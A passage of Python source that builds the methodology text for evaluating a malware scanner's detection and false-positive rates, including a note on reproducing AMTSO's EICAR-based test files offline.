        "2. Each corpus is scanned once by the scanner `sentinel scan` builds (same checks, rules and threshold), "
        "with the scan cache off and an empty allowlist.",
        "3. A threat counts as detected if its score reaches the quarantine threshold; a clean file counts as a "
        "false positive if it does.",
        "4. `tests/test_eval.py` fails if the held-out detection rate falls or either clean false-positive rate "
        "rises against `sentinel/data/eval_baseline.json`.",
        "",
        "AMTSO note: the AMTSO feature-settings checks are web pages that deliver EICAR in different ways; the "
        "samples reproduce the file-based ones offline. AMTSO's potentially-unwanted-application test file was "
        "not included: its exact content could not be verified offline.",
        "",
        LIMITS,
    ]
    return "\n".join(lines) + "\n"
